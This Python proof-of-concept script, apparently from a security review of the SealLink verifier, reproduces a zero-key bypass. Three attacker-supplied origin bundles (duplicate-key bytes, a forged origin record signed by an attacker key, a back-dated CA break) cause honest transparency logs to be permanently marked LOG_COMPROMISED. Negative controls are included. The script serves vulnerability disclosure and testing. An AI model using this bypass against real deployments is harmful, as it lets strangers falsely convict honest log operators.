#!/usr/bin/env python3
"""PoC B-02 [BLOCKER]: Complete Zero-Key Bypass of D22-FIX-02 (R21-3 B-02) — Mode 4 `cp_next_raw_hex`
Permanently Convicts Honest Post-Origin Transparency Logs (`LOG_COMPROMISED`) via Attacker-Supplied
`origin_bundle` (`WIRE_DUPLICATE` Bytes, Pure-JSON Fake `0x09` `WIRE_SIGNATURE`, or Upstream CA
`CRED_ISSUER_CLOSED`).

Target: SealLink v1.0.0-draft.22 @ commit 20750efe02d677e7ec7922bb781577bebe9f4c81
Root Cause:
  tools/seallink_verifier.py:11182-11192 (`_CONCLUSIVE_FRAUD_SIG_ERRS`)
  + tools/seallink_verifier.py:11981-11993 (`verify_log_fraud` Mode 4 `cp_next_raw_hex`)
  + tools/seallink_verifier.py:3899-3913 (`verify_issuer_role_at_height` -> `_verify_rebound_pin` -> `verify_origin_and_status`)

D22-FIX-02 replaced Mode 4 `cp_next_raw_hex`'s transient-error denylist with `_CONCLUSIVE_FRAUD_SIG_ERRS`
(which includes `"WIRE_DUPLICATE"`, `"WIRE_SIGNATURE"`, `"CRED_ISSUER_CLOSED"`, `"NAME_NOT_FOUND"`, etc.).
However, `verify_issuer_role_at_height` calls `_verify_rebound_pin` -> `verify_origin_and_status(origin_bundle)`
WITHOUT verifying `origin_id == expected_origin_id` first and WITHOUT isolating origin/CA errors from `cp_next`'s
own signature verification!

Therefore, on ANY 100% honest transparency log that adopts `link.origin` after genesis (e.g., `B_2` Step 3
activation during a `0x13` voluntary rebind, or post-genesis origin certification between `cp_1` and `cp_2`),
an unauthenticated stranger holding ZERO victim/log/CA keys can pass `cp_1` (pre-origin -> `_auth_cp` ADMIT)
and `cp_2` (post-origin, valid!) as `cp_next_raw_hex`, paired with:
  - EXPLOIT A: `origin_bundle={"origin": b'{"a":1,"a":2}'}` -> `verify_origin_and_status` returns
    `"WIRE_DUPLICATE"` (in `_CONCLUSIVE_FRAUD_SIG_ERRS`) -> PERMANENT `LOG_COMPROMISED`!
  - EXPLOIT B (Pure JSON, zero `bytes`): Attacker anchors a permissionless fake `0x09` naming trusted CA
    `id/gov` signed by attacker's random key `k_atk` -> `verify_origin_and_status` returns `"WIRE_SIGNATURE"`
    (in `_CONCLUSIVE_FRAUD_SIG_ERRS`) -> PERMANENT `LOG_COMPROMISED`!
  - EXPLOIT C (Upstream CA break): Trusted origin CA `id/gov` later publishes a back-dated `0x0b(role="cred")`
    -> `verify_origin_and_status` returns `"CRED_ISSUER_CLOSED"` (in `_CONCLUSIVE_FRAUD_SIG_ERRS`, even though
    Mode 4 passed `ignore_role_break=True`!) -> PERMANENT `LOG_COMPROMISED`!

Includes strict Draft 2020-12 JSON Schema validation (`enforce_schemas=True, require_jsonschema=True`),
POSITIVE EXPLOIT ASSERTIONS (A, B, C), and NEGATIVE CONTROLS (live `cp_1` & `cp_2` both ADMIT; Mode 4 with
`origin_bundle=None` -> `REFUSE ORIGIN_UNVERIFIED` with 0 closures; Mode 4 with honest `ob_real` ->
`REFUSE RECOVERY_FORBIDDEN` with 0 closures).
"""
from __future__ import annotations

import copy
import hashlib
import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import ChainView, FencedJournal, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
CHAIN_SCOPE = ("main", GENESIS)
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def sign_env(payload: dict[str, Any], k: dict[str, Any]) -> dict[str, Any]:
    sig = sl.schnorr_sign(sl.signing_digest(payload), k["sk"])
    return {"payload": payload, "signatures": {"policy": k["role_pol"], "sigs": [{"pk": k["xonly"], "sig": sig}]}}


def fresh_journal(label: str) -> FencedJournal:
    jid = h32(label)
    j = FencedJournal(jid, write_token=1, chain_scope=CHAIN_SCOPE)
    j.external_witness = {
        "journal_id": jid,
        "pos": 0,
        "commitment": j.commitment,
        "active_write_token": 1,
        "network": "main",
        "genesis": GENESIS,
    }
    return j


def build_world(*, add_ca_break: bool = False) -> dict[str, Any]:
    tip_h = 750000
    now = 1770000000
    blocks = {bh(h): h for h in range(748000, tip_h + 1)}
    block_times = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}

    k_fund = kp("fund")
    fund_txid = h32("fund")
    w_in = {"prev_txid": fund_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_fund["cpk"]]}

    def mk_tx(txid: str, h: int, outs: list[dict[str, Any]], inputs: list[dict[str, Any]] | None = None, version: int = 2) -> dict[str, Any]:
        out_map = {}
        for o in outs:
            v_idx = o["vout"]
            o_clean = {k: v for k, v in o.items() if k != "vout"}
            out_map[str(v_idx)] = o_clean
        return {
            "version": version,
            "confirmed_height": h,
            "block_hash": bh(h),
            "block_time": block_times[str(h)],
            "inputs": inputs if inputs is not None else [w_in],
            "outputs": out_map,
        }

    txs: dict[str, Any] = {
        fund_txid: mk_tx(fund_txid, 748000, [{"vout": 0, "value_sat": 1_000_000, "script_pubkey_hex": k_fund["spk"]}], inputs=[]),
    }

    # 1. Trusted origin certifier id/gov
    k_gov_o, k_gov_c = kp("gov-o"), kp("gov-c")
    gov_reg_tx = h32("gov-reg")
    gov_reg = {"txid": gov_reg_tx, "vout": 0}
    gov_val_b = json.dumps({"link": {"cred": k_gov_c["xonly"]}}, separators=(",", ":"), sort_keys=True).encode()
    gov_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(k_gov_o["spk"]), name=b"id/gov", rand=b"\x01" * 20, value=gov_val_b).hex()
    txs[gov_reg_tx] = mk_tx(gov_reg_tx, 748100, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": gov_spk}], version=0x7100)
    gov_updates = [
        {
            "op": "NAME_FIRSTUPDATE",
            "txid": gov_reg_tx,
            "vout": 0,
            "confirmed_height": 748100,
            "block_hash": bh(748100),
            "output_script_hex": gov_spk,
            "owner_policy": k_gov_o["owner_pol"],
            "firstupdate_self_funded": True,
        }
    ]
    if add_ca_break:
        # Upstream CA publishes a back-dated 0x0b(role="cred", h_c=748100) at height 748600
        ca_brk_tx = h32("gov-0x0b-cred")
        brk_obj = {
            "compromised_policy": k_gov_c["role_pol"],
            "genesis": GENESIS,
            "h_c": 748100,
            "issuer": {"name": "id/gov", "registration": gov_reg},
            "name_input": gov_reg,
            "role": "cred",
            "type": "seallink-credential-break/1",
        }
        brk_comm = sl.signing_digest(brk_obj).hex()
        gov_u1_spk = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_gov_o["spk"]), name=b"id/gov", value=gov_val_b).hex()
        op0b_spk = sl.encode_opreturn(0x0B, brk_comm, h_c=748100).hex()
        txs[gov_reg_tx]["outputs"]["0"]["spent_by_txid"] = ca_brk_tx
        txs[ca_brk_tx] = mk_tx(
            ca_brk_tx,
            748600,
            [
                {"vout": 0, "value_sat": 1000, "script_pubkey_hex": gov_u1_spk},
                {"vout": 1, "value_sat": 0, "script_pubkey_hex": op0b_spk},
            ],
            inputs=[{"prev_txid": gov_reg_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_gov_o["cpk"]]}],
            version=0x7100,
        )
        gov_updates.append(
            {
                "op": "NAME_UPDATE",
                "txid": ca_brk_tx,
                "vout": 0,
                "confirmed_height": 748600,
                "block_hash": bh(748600),
                "output_script_hex": gov_u1_spk,
                "owner_policy": k_gov_o["owner_pol"],
                "prev_input": {"txid": gov_reg_tx, "vout": 0, "sighash_bytes": [1], "witness_policy": k_gov_o["owner_pol"]},
                "opreturn_hex": op0b_spk,
            }
        )

    # 2. Honest origin-bound log operator undergoing a standard 0x13 voluntary rebind B_1 (id/log-op-old) -> B_2 (id/log-op):
    #    - Height 748140: id/gov issues real origin cert (0x09) for B_1 = id/log-op-old
    #    - Height 748145: B_1 registers with link.origin = real_oid; Height 748146: 0x0c binds B_1
    #    - Height 748150: B_2 (id/log-op) registers (Step 1: NO link.origin yet; vout 1 = T_offer consent coin)
    #    - Height 748170: B_1 publishes 0x13 voluntary rebind (delay_blocks=10) spending B_1:0 + B_2:1 (T_offer)
    #    - Height 748200: B_2 publishes honest cp_1 (seq=1, pre-Step 3 activation -> no link.origin yet)
    #    - Height 748260: B_2 completes 0x13 Step 3 activation via NAME_UPDATE setting link.origin = real_oid
    #    - Height 748300: B_2 publishes honest cp_2 (seq=2, post-origin)
    k_b1_o = kp("b1-o")
    k_op_o, k_op_c, k_op_init = kp("op-o"), kp("op-c"), kp("op-init")
    k_op_bind, k_op_stat = kp("op-bind"), kp("op-stat")
    k_s0, k_s1, k_s2 = kp("seal0"), kp("seal1"), kp("seal2")

    op_seals_tx = h32("op-seals")
    b1_reg_tx = h32("b1-reg")
    b1_reg = {"txid": b1_reg_tx, "vout": 0}
    b1_13_tx = h32("b1-0x13")
    op_reg_tx = h32("op-reg")
    op_reg = {"txid": op_reg_tx, "vout": 0}
    op_bind_tx = h32("op-bind-0x0c")
    txs[op_seals_tx] = mk_tx(
        op_seals_tx,
        748135,
        [
            {"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_op_bind["spk"], "spent_by_txid": op_bind_tx},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_op_stat["spk"]},
        ],
    )
    op_pin = {"name": "id/log-op", "registration": op_reg, "owner_policy": k_op_o["owner_pol"]}
    op_cred_pin = {**op_pin, "role_policy": k_op_c["role_pol"]}

    real_orig_p = {
        "type": "seallink-origin/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_class": "organization",
        "issuer": {"name": "id/gov", "registration": gov_reg, "owner_policy": k_gov_o["owner_pol"], "role_policy": k_gov_c["role_pol"]},
        "request_sha256": h32("op-req"),
        "subject_initial_key": k_op_init["xonly"],
        "binding_seal": {"txid": op_seals_tx, "vout": 0, "script_policy": k_op_bind["owner_pol"]},
        "status_seal": {"txid": op_seals_tx, "vout": 1, "script_policy": k_op_stat["owner_pol"]},
        "claims": {"intended_name": "id/log-op-old", "intended_owner_policy": k_b1_o["owner_pol"]},
        "name_recovery": {"mode": "none"},
    }
    real_orig_env = sign_env(real_orig_p, k_gov_c)
    real_oid = sl.object_id(real_orig_p)
    real_orig_tx = h32("op-real-orig-0x09")
    txs[real_orig_tx] = mk_tx(real_orig_tx, 748140, [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(real_orig_env)).hex()}])

    real_nb = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": real_oid,
        "seq": 1,
        "binding_mode": "initial",
        "name": "id/log-op-old",
        "registration": b1_reg,
        "owner_policy": k_b1_o["owner_pol"],
    }
    txs[op_bind_tx] = mk_tx(
        op_bind_tx,
        748146,
        [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x0C, sl.object_id(real_nb), reg_txid_hex=b1_reg_tx, reg_vout=0).hex()}],
        inputs=[{"prev_txid": op_seals_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_op_bind["cpk"]]}],
    )

    # B_1 (id/log-op-old) history: NAME_FIRSTUPDATE (link.origin=real_oid) -> 0x13 rebind to B_2
    b1_v0 = json.dumps({"link": {"origin": real_oid}}, separators=(",", ":"), sort_keys=True).encode()
    b1_u0_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(k_b1_o["spk"]), name=b"id/log-op-old", rand=b"\x04" * 20, value=b1_v0).hex()
    b1_u1_spk = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_b1_o["spk"]), name=b"id/log-op-old", value=b"{}").hex()
    b2_cand_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS,
        "origin_id": real_oid,
        "seq": 2,
        "binding_mode": "voluntary",
        "supersedes_binding_id": sl.object_id(real_nb),
        "name": "id/log-op",
        "registration": op_reg,
        "owner_policy": k_op_o["owner_pol"],
        "delay_blocks": 144,
        "consent_outpoint": {"txid": op_reg_tx, "vout": 1},
    }
    op13_spk = sl.encode_opreturn(0x13, sl.object_id(b2_cand_obj), b2_reg_txid_hex=op_reg_tx, b2_reg_vout=0, delay_blocks=144).hex()
    txs[b1_reg_tx] = mk_tx(b1_reg_tx, 748145, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": b1_u0_spk, "spent_by_txid": b1_13_tx}], version=0x7100)
    txs[b1_13_tx] = mk_tx(
        b1_13_tx,
        748170,
        [
            {"vout": 0, "value_sat": 1000, "script_pubkey_hex": b1_u1_spk},
            {"vout": 1, "value_sat": 0, "script_pubkey_hex": op13_spk},
        ],
        inputs=[
            {"prev_txid": b1_reg_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_b1_o["cpk"]]},
            {"prev_txid": op_reg_tx, "prev_vout": 1, "witness": [DUMMY_DER, k_op_o["cpk"]]},
        ],
        version=0x7100,
    )

    # B_2 (id/log-op) history: u0 (Step 1, pre-origin, plus vout 1 T_offer) -> u1 (Step 3, binds link.origin=real_oid)
    v0_b = json.dumps({"link": {"cred": k_op_c["xonly"]}}, separators=(",", ":"), sort_keys=True).encode()
    v1_b = json.dumps({"link": {"cred": k_op_c["xonly"], "origin": real_oid}}, separators=(",", ":"), sort_keys=True).encode()
    u0_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(k_op_o["spk"]), name=b"id/log-op", rand=b"\x02" * 20, value=v0_b).hex()
    u1_spk = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(k_op_o["spk"]), name=b"id/log-op", value=v1_b).hex()
    op_u1_tx = h32("op-u1-origin")
    txs[op_reg_tx] = mk_tx(
        op_reg_tx,
        748150,
        [
            {"vout": 0, "value_sat": 1000, "script_pubkey_hex": u0_spk, "spent_by_txid": op_u1_tx},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_op_o["spk"], "spent_by_txid": b1_13_tx},
        ],
        version=0x7100,
    )
    txs[op_u1_tx] = mk_tx(
        op_u1_tx,
        748320,
        [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": u1_spk}],
        inputs=[{"prev_txid": op_reg_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_op_o["cpk"]]}],
        version=0x7100,
    )

    # 3. Honest 0x14 transparency log spine: gen_tx -> cp_1 (pre-origin, h=748200) -> cp_2 (post-origin, h=748300)
    gen_tx = h32("log-gen")
    gen_op = {"txid": gen_tx, "vout": 0}
    lid = sl.compute_log_id("main", GENESIS, "cred", "id/log-op", op_reg, gen_op)

    cp1_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "cred",
        "issuer": op_cred_pin,
        "log_id": lid,
        "genesis_seal_outpoint": gen_op,
        "seq": 1,
        "prev_log_outpoint": gen_op,
        "terminal": False,
        "batch_count": 0,
        "cumulative_entries_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "next_log_vout": 1,
        "next_log_policy": k_s1["owner_pol"],
    }
    cp1_env = sign_env(cp1_p, k_op_c)
    cp1_tx = h32("log-cp1")
    cp1_sid = sl.checkpoint_state_id(cp1_p)

    cp2_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "cred",
        "issuer": op_cred_pin,
        "log_id": lid,
        "genesis_seal_outpoint": gen_op,
        "seq": 2,
        "prev_log_outpoint": {"txid": cp1_tx, "vout": 1},
        "prev_checkpoint_id": cp1_sid,
        "terminal": False,
        "batch_count": 0,
        "cumulative_entries_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, cp1_sid).hex(),
        "next_log_vout": 1,
        "next_log_policy": k_s2["owner_pol"],
    }
    cp2_env = sign_env(cp2_p, k_op_c)
    cp2_tx = h32("log-cp2")
    cp2_raw_bytes = sl.jcs_encode(cp2_env)

    txs[gen_tx] = mk_tx(gen_tx, 748180, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_s0["spk"], "spent_by_txid": cp1_tx}])
    txs[cp1_tx] = mk_tx(
        cp1_tx,
        748200,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_s1["spk"], "spent_by_txid": cp2_tx},
        ],
        inputs=[{"prev_txid": gen_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_s0["cpk"]]}],
    )
    txs[cp2_tx] = mk_tx(
        cp2_tx,
        748350,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp2_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_s2["spk"]},
        ],
        inputs=[{"prev_txid": cp1_tx, "prev_vout": 1, "witness": [DUMMY_DER, k_s1["cpk"]]}],
    )

    # 4. Permissionless attacker fake 0x09 origin signed by attacker's random key k_atk (ZERO victim/CA keys!)
    k_atk = kp("attacker-random")
    fake_orig_p = copy.deepcopy(real_orig_p)
    fake_orig_p["request_sha256"] = h32("attacker-fake-req")
    fake_orig_env = sign_env(fake_orig_p, k_atk)  # Signed by attacker, NOT id/gov!
    fake_orig_tx = h32("attacker-fake-0x09")
    txs[fake_orig_tx] = mk_tx(fake_orig_tx, 748310, [{"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(fake_orig_env)).hex()}])

    cv = ChainView(
        {
            "network": "main",
            "genesis": GENESIS,
            "tip_height": tip_h,
            "tip_hash": bh(tip_h),
            "tip_header_time": now,
            "tip_first_sight": now,
            "tip_median_time_past": now - 300,
            "now": now,
            "clock_watermark": now,
            "clock_source": "operational_utc",
            "credible_utc_interval": [now - 5, now + 5],
            "best_header_height": tip_h,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "observation_bracket": {
                "consistent": True,
                "start": {"hash": bh(tip_h), "height": tip_h},
                "end": {"hash": bh(tip_h), "height": tip_h},
            },
            "comparison_peers": [{"id": "p1", "healthy": True, "height": tip_h, "hash_at_tip": bh(tip_h)}],
            "blocks": blocks,
            "block_times": block_times,
            "txs": txs,
            "names": {
                "id/gov": {
                    "registration": gov_reg,
                    "expired": False,
                    "expires_at_height": tip_h + 35000,
                    "history_truncated": False,
                    "updates": gov_updates,
                },
                "id/log-op-old": {
                    "registration": b1_reg,
                    "expired": False,
                    "expires_at_height": tip_h + 35000,
                    "history_truncated": False,
                    "updates": [
                        {
                            "op": "NAME_FIRSTUPDATE",
                            "txid": b1_reg_tx,
                            "vout": 0,
                            "confirmed_height": 748145,
                            "block_hash": bh(748145),
                            "output_script_hex": b1_u0_spk,
                            "owner_policy": k_b1_o["owner_pol"],
                            "firstupdate_self_funded": True,
                        },
                        {
                            "op": "NAME_UPDATE",
                            "txid": b1_13_tx,
                            "vout": 0,
                            "confirmed_height": 748170,
                            "block_hash": bh(748170),
                            "output_script_hex": b1_u1_spk,
                            "owner_policy": k_b1_o["owner_pol"],
                            "prev_input": {"txid": b1_reg_tx, "vout": 0, "sighash_bytes": [1], "witness_policy": k_b1_o["owner_pol"]},
                            "opreturn_hex": op13_spk,
                        },
                    ],
                },
                "id/log-op": {
                    "registration": op_reg,
                    "expired": False,
                    "expires_at_height": tip_h + 35000,
                    "history_truncated": False,
                    "updates": [
                        {
                            "op": "NAME_FIRSTUPDATE",
                            "txid": op_reg_tx,
                            "vout": 0,
                            "confirmed_height": 748150,
                            "block_hash": bh(748150),
                            "output_script_hex": u0_spk,
                            "owner_policy": k_op_o["owner_pol"],
                            "firstupdate_self_funded": True,
                        },
                        {
                            "op": "NAME_UPDATE",
                            "txid": op_u1_tx,
                            "vout": 0,
                            "confirmed_height": 748320,
                            "block_hash": bh(748320),
                            "output_script_hex": u1_spk,
                            "owner_policy": k_op_o["owner_pol"],
                            "prev_input": {"txid": op_reg_tx, "vout": 0, "sighash_bytes": [1], "witness_policy": k_op_o["owner_pol"]},
                        },
                    ],
                },
            },
        }
    )

    fraud_m4 = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "cred",
        "log_id": lid,
        "genesis_seal_outpoint": gen_op,
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_prev": cp1_env,
        "cp_prev_txid": cp1_tx,
        "cp_next_raw_hex": cp2_raw_bytes.hex(),
        "cp_next_txid": cp2_tx,
    }

    return {
        "cv": cv,
        "v": Tier1Verifier("main", GENESIS, trusted_origin_issuer_pins=[{"name": "id/gov", "registration": gov_reg}], enforce_schemas=True, require_jsonschema=True),
        "cp1_env": cp1_env,
        "cp1_tx": cp1_tx,
        "cp2_env": cp2_env,
        "cp2_tx": cp2_tx,
        "ob_real": {
            "origin": real_orig_env,
            "origin_anchor_txid": real_orig_tx,
            "name_binding": real_nb,
            "name_binding_txid": op_bind_tx,
            "voluntary_rebind_bindings": [b2_cand_obj],
        },
        "ob_real_bare": {
            "origin": real_orig_env,
            "origin_anchor_txid": real_orig_tx,
            "name_binding": real_nb,
            "name_binding_txid": op_bind_tx,
        },
        "ob_fake_json": {
            "origin": fake_orig_env,
            "origin_anchor_txid": fake_orig_tx,
        },
        "fraud_m4": fraud_m4,
    }


def main() -> None:
    print("=== PoC B-02 [BLOCKER]: Mode 4 cp_next_raw_hex Origin-Bundle Error Smuggling Kills Honest Logs ===")
    w = build_world(add_ca_break=False)
    v, cv = w["v"], w["cv"]

    # Sanity + NEGATIVE CONTROLS:
    # 1. Both cp_1 (pre-Step 3 activation) and cp_2 (post-Step 3 activation) are 100% honest and ADMIT live!
    r_cp1 = v.verify_log_checkpoint(w["cp1_env"], w["cp1_tx"], cv, is_head=False)
    r_cp2 = v.verify_log_checkpoint(w["cp2_env"], w["cp2_tx"], cv, origin_bundle=w["ob_real"], is_head=True)
    print(f"[SANITY] Honest cp_1={r_cp1.verdict}/{r_cp1.refusal_code} | Honest cp_2={r_cp2.verdict}/{r_cp2.refusal_code}")
    assert r_cp1.verdict == "ADMIT" and r_cp2.verdict == "ADMIT"

    # 2. Negative Control 1 (D22-FIX-02 closed draft.21 vector): origin_bundle=None -> REFUSE ORIGIN_UNVERIFIED, 0 closures
    j_n1 = fresh_journal("neg1")
    r_n1 = v.verify_log_fraud(w["fraud_m4"], cv, journal=j_n1, origin_bundle=None)
    print(f"[NEGATIVE CONTROL 1: origin_bundle=None]    {r_n1.verdict} {r_n1.refusal_code} | closures={len(j_n1.closures)}")
    assert r_n1.verdict == "REFUSE" and r_n1.refusal_code == "ORIGIN_UNVERIFIED" and len(j_n1.closures) == 0

    # 3. Negative Control 2: honest ob_real -> REFUSE (non-convicting), 0 closures
    j_n2 = fresh_journal("neg2")
    r_n2 = v.verify_log_fraud(w["fraud_m4"], cv, journal=j_n2, origin_bundle=w["ob_real"])
    print(f"[NEGATIVE CONTROL 2: honest ob_real]        {r_n2.verdict} {r_n2.refusal_code} | closures={len(j_n2.closures)}")
    assert r_n2.verdict == "REFUSE" and len(j_n2.closures) == 0

    # POSITIVE EXPLOIT A: Malformed duplicate-key bytes in origin_bundle -> WIRE_DUPLICATE -> LOG_COMPROMISED!
    j_a = fresh_journal("exp-a")
    r_a = v.verify_log_fraud(w["fraud_m4"], cv, journal=j_a, origin_bundle={"origin": b'{"a":1,"a":2}'})
    r_a_post = v.verify_log_checkpoint(w["cp1_env"], w["cp1_tx"], cv, journal=j_a, is_head=False)
    print(f"[EXPLOIT A: WIRE_DUPLICATE bytes]           Mode4={r_a.verdict}/{r_a.refusal_code} closures={len(j_a.closures)} | honest cp_1 after={r_a_post.verdict} {r_a_post.refusal_code}")
    assert r_a.verdict == "ADMIT" and len(j_a.closures) == 1
    assert r_a_post.verdict == "REFUSE" and r_a_post.refusal_code == "LOG_COMPROMISED"

    # POSITIVE EXPLOIT B: Pure-JSON permissionless fake 0x09 (zero bytes, zero keys!) -> WIRE_SIGNATURE -> LOG_COMPROMISED!
    j_b = fresh_journal("exp-b")
    r_b = v.verify_log_fraud(w["fraud_m4"], cv, journal=j_b, origin_bundle=w["ob_fake_json"])
    r_b_post = v.verify_log_checkpoint(w["cp1_env"], w["cp1_tx"], cv, journal=j_b, is_head=False)
    print(f"[EXPLOIT B: pure-JSON fake 0x09 WIRE_SIG]   Mode4={r_b.verdict}/{r_b.refusal_code} closures={len(j_b.closures)} | honest cp_1 after={r_b_post.verdict} {r_b_post.refusal_code}")
    assert r_b.verdict == "ADMIT" and len(j_b.closures) == 1
    assert r_b_post.verdict == "REFUSE" and r_b_post.refusal_code == "LOG_COMPROMISED"

    # POSITIVE EXPLOIT C: Upstream CA back-dated 0x0b(role="cred") -> CRED_ISSUER_CLOSED -> LOG_COMPROMISED despite ignore_role_break=True!
    w_c = build_world(add_ca_break=True)
    j_c = fresh_journal("exp-c")
    r_c = w_c["v"].verify_log_fraud(w_c["fraud_m4"], w_c["cv"], journal=j_c, origin_bundle=w_c["ob_real_bare"])
    r_c_post = w_c["v"].verify_log_checkpoint(w_c["cp1_env"], w_c["cp1_tx"], w_c["cv"], journal=j_c, is_head=False)
    print(f"[EXPLOIT C: upstream CA CRED_ISSUER_CLOSED] Mode4={r_c.verdict}/{r_c.refusal_code} closures={len(j_c.closures)} | honest cp_1 after={r_c_post.verdict} {r_c_post.refusal_code}")
    assert r_c.verdict == "ADMIT" and len(j_c.closures) == 1
    assert r_c_post.verdict == "REFUSE" and r_c_post.refusal_code == "LOG_COMPROMISED"

    print("B-02 REPRODUCED SUCCESSFULLY (3/3 Mode 4 origin-bundle bypasses permanently convict honest log with LOG_COMPROMISED).")


if __name__ == "__main__":
    main()
